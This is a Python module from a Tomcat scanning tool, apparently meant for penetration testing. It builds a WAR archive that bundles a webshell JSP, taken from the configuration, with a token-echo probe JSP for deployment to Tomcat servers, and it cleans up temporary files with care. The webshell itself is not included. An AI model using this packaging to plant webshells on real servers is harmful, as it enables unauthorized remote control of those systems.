# -*- coding: utf-8 -*-
# @File    : war.py
# @Project : TomcatScan
"""WAR 打包工具：在受限临时目录中生成含 Webshell 与验证探针的 WAR 并负责清理。"""

import logging
import os
import shutil
import tempfile
import zipfile

from colorama import Fore, Style

from common.common import get_shell_content
from common.scan_utils import generate_random_string, build_probe_jsp

logger = logging.getLogger(__name__)

TEMP_DIR_PREFIX = "tomcatscan_"
PROBE_TOKEN_PREFIX = "wbtok-"


def get_probe_info(random_string):
    """
    根据 WAR 上下文随机串返回探针文件名与期望回显标记。

    参数:
        random_string (str): WAR 的随机上下文名

    返回:
        tuple[str, str]: (探针 JSP 文件名, 期望 token)
    """
    return f"p{random_string}.jsp", f"{PROBE_TOKEN_PREFIX}{random_string}"


def cleanup_war(war_file_path):
    """
    删除 WAR 文件；若其位于 generate_war 创建的临时目录中，同时清理该目录。

    参数:
        war_file_path (str): WAR 文件路径
    """
    if not war_file_path:
        return
    try:
        if os.path.isfile(war_file_path):
            os.remove(war_file_path)
    except OSError as e:
        logger.error("[-] 删除 WAR 文件失败: %s", e)
    parent = os.path.dirname(os.path.abspath(war_file_path))
    if os.path.basename(parent).startswith(TEMP_DIR_PREFIX):
        shutil.rmtree(parent, ignore_errors=True)


def generate_war(config):
    """
    在受限临时目录生成包含 Webshell 与唯一标记探针的 WAR，并清理临时 JSP。

    参数:
        config (dict): 配置字典，包含 shell 内容

    返回:
        tuple: (WAR 文件完整路径, 上下文随机串, JSP 文件名)，失败时均为 None
    """
    shell_content = get_shell_content(config)
    if not shell_content:
        logger.error("[-] 未读取到 shell 载荷，无法生成 WAR 包")
        return None, None, None
    random_string = generate_random_string()
    war_base_name = f"{random_string}.war"
    shell_file_name = f"{generate_random_string()}.jsp"
    probe_name, probe_token = get_probe_info(random_string)
    logger.info(f"{Fore.CYAN}[*] 生成随机 WAR 文件名: {war_base_name}，随机 JSP 文件名: {shell_file_name}，"
                f"验证探针: {probe_name}{Style.RESET_ALL}")

    temp_dir = tempfile.mkdtemp(prefix=TEMP_DIR_PREFIX)
    war_path = os.path.join(temp_dir, war_base_name)
    temp_jsp = os.path.join(temp_dir, shell_file_name)
    try:
        # 使用 O_EXCL + 0600 创建临时 JSP，避免符号链接抢占
        fd = os.open(temp_jsp, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, 'w', encoding='utf-8') as jsp_file:
            jsp_file.write(shell_content)

        with zipfile.ZipFile(war_path, 'w', zipfile.ZIP_DEFLATED) as war:
            war.write(temp_jsp, shell_file_name)
            war.writestr(probe_name, build_probe_jsp(probe_token))
        if os.name == 'posix':
            try:
                os.chmod(war_path, 0o600)
            except OSError:
                pass
        return war_path, random_string, shell_file_name
    except OSError as e:
        logger.error("[-] WAR 包生成失败: %s", e)
        shutil.rmtree(temp_dir, ignore_errors=True)
        return None, None, None
    finally:
        # 无论成功与否都清理临时 JSP 文件
        if os.path.isfile(temp_jsp):
            try:
                os.remove(temp_jsp)
            except OSError as e:
                logger.error("[-] 删除临时 JSP 文件失败: %s", e)
